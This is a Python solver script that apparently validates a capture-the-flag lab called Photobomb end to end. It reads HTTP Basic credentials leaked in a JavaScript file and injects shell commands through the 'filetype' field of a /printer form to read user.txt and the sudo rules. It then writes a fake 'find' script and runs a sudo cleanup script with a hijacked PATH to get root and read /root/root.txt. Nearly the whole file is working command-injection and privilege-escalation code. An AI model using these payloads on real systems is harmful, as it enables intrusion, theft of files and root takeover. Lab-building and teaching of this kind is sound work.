#!/usr/bin/env python3
"""Independent network-only player for each Photobomb Challenge."""
import base64
import os
import socket
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://photobomb-target").rstrip("/")
SCENARIO = os.environ.get("SCENARIO", "integrated")
if SCENARIO not in {"user", "root", "integrated"}:
    raise SystemExit(f"Unknown Photobomb scenario: {SCENARIO}")

EXPECTED_USER_FLAG = os.environ.get("EXPECTED_USER_FLAG", "")
EXPECTED_ROOT_FLAG = os.environ.get("EXPECTED_ROOT_FLAG", "")
if SCENARIO in {"user", "integrated"} and not EXPECTED_USER_FLAG:
    raise SystemExit("Expected User Flag is required for this scenario")
if SCENARIO in {"root", "integrated"} and not EXPECTED_ROOT_FLAG:
    raise SystemExit("Expected Root Flag is required for this scenario")

AUTH = "Basic " + base64.b64encode(b"pH0t0:b0Mb!").decode()
PHOTO = "voicu-apostol-MWER49YaD-M-unsplash.jpg"


def request(path, body=None, auth=False, timeout=15):
    headers = {}
    if auth:
        headers["Authorization"] = AUTH
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(BASE + path, data=body, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, response.headers, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.headers, error.read()


def submit(filetype, dimensions):
    body = urllib.parse.urlencode({
        "photo": PHOTO,
        "filetype": filetype,
        "dimensions": dimensions,
    }).encode()
    return request("/printer", body=body, auth=True, timeout=20)


host = urllib.parse.urlsplit(BASE).hostname
with socket.create_connection((host, 22), timeout=5) as sock:
    assert sock.recv(180).startswith(b"SSH-2.0-"), "OpenSSH banner missing"

status, _, home = request("/")
assert status == 200 and b"Welcome to your new Photobomb franchise" in home

status, _, js = request("/photobomb.js")
assert status == 200 and b"pH0t0" in js and b"b0Mb!" in js, "Tech-support credential clue missing"

status, _, _ = request("/printer")
assert status == 401, f"/printer must require HTTP Basic Auth, got {status}"
status, _, page = request("/printer", auth=True)
assert status == 200 and b"Select an image" in page and PHOTO.encode() in page
print(f"PASS [{SCENARIO}]: public reconnaissance -> JavaScript credential clue -> protected printer", flush=True)

status, headers, image = submit("jpg", "300x200")
assert status == 200 and headers.get("Content-Type", "").startswith("image/jpeg")
assert image.startswith(b"\xff\xd8"), "Normal ImageMagick conversion did not return JPEG"
print("PASS: normal printer request executes real ImageMagick conversion", flush=True)

submit("jpg; /usr/bin/id > public/ui_images/identity-proof.txt;#", "777x555")
status, _, identity = request("/ui_images/identity-proof.txt")
assert status == 200 and b"uid=1000(wizard)" in identity, (
    "Command injection did not execute as the wizard application account: " + repr(identity[:500])
)
print("PASS: real command injection executes as UID 1000 (wizard)", flush=True)

if SCENARIO in {"user", "integrated"}:
    submit(
        "jpg; /bin/cp /home/wizard/user.txt public/ui_images/user-proof.txt;#",
        "600x400",
    )
    status, _, user_proof = request("/ui_images/user-proof.txt")
    assert status == 200 and EXPECTED_USER_FLAG.encode() in user_proof, (
        "The command-injection path did not expose the exact per-instance User Flag"
    )
    print("PASS: exact per-instance User Flag retrieved through the public HTTP path", flush=True)

if SCENARIO in {"root", "integrated"}:
    submit("jpg; /usr/bin/sudo -n -l > public/ui_images/sudo-rules.txt 2>&1;#", "1000x1500")
    status, _, sudo_rules = request("/ui_images/sudo-rules.txt")
    assert status == 200 and b"/opt/cleanup.sh" in sudo_rules and b"NOPASSWD" in sudo_rules, (
        "The expected passwordless cleanup-script sudo rule is missing: " + repr(sudo_rules[:500])
    )
    print("PASS: wizard has the expected native sudo SETENV cleanup-script rule", flush=True)

    submit("jpg; /bin/cat /opt/cleanup.sh > public/ui_images/cleanup.sh;#", "1000x1501")
    status, _, cleanup = request("/ui_images/cleanup.sh")
    assert status == 200 and b"find source_images" in cleanup and b"/usr/bin/find" not in cleanup, (
        "The maintenance script does not expose the expected relative find invocation"
    )

    submit("jpg; /bin/cat /opt/.bashrc > public/ui_images/opt-bashrc.txt;#", "1000x1502")
    status, _, bashrc = request("/ui_images/opt-bashrc.txt")
    assert status == 200 and b"enable -n [" in bashrc, (
        "The maintenance shell configuration did not expose the expected disabled Bash builtin"
    )
    print("PASS: actual cleanup script and Bash configuration confirm PATH lookup behavior", flush=True)

    root_payload = (
        "jpg; printf '%s\\n' '#!/bin/sh' "
        "'/usr/bin/id > /home/wizard/photobomb/public/ui_images/root-proof.txt' "
        "'/bin/cat /root/root.txt >> /home/wizard/photobomb/public/ui_images/root-proof.txt' "
        "> /home/wizard/photobomb/find; chmod 0755 /home/wizard/photobomb/find; "
        "/usr/bin/sudo -n PATH=/home/wizard/photobomb:/usr/bin:/bin /opt/cleanup.sh "
        "> /home/wizard/photobomb/public/ui_images/sudo-output.txt 2>&1;#"
    )
    submit(root_payload, "150x100")
    status, _, root_proof = request("/ui_images/root-proof.txt")
    if status != 200 or b"uid=0(root)" not in root_proof:
        debug_status, _, debug = request("/ui_images/sudo-output.txt")
        raise AssertionError(
            "PATH-hijack root proof missing; sudo output status="
            + str(debug_status) + " body=" + repr(debug[:1000])
            + " root_status=" + str(status) + " root_body=" + repr(root_proof[:1000])
        )
    assert EXPECTED_ROOT_FLAG.encode() in root_proof, (
        "The PATH-hijack route did not return the exact per-instance Root Flag"
    )
    print("PASS: sudo SETENV cleanup script -> writable PATH entry -> UID 0 and exact Root Flag", flush=True)

print(f"PASS: {SCENARIO} completed from a clean target instance", flush=True)
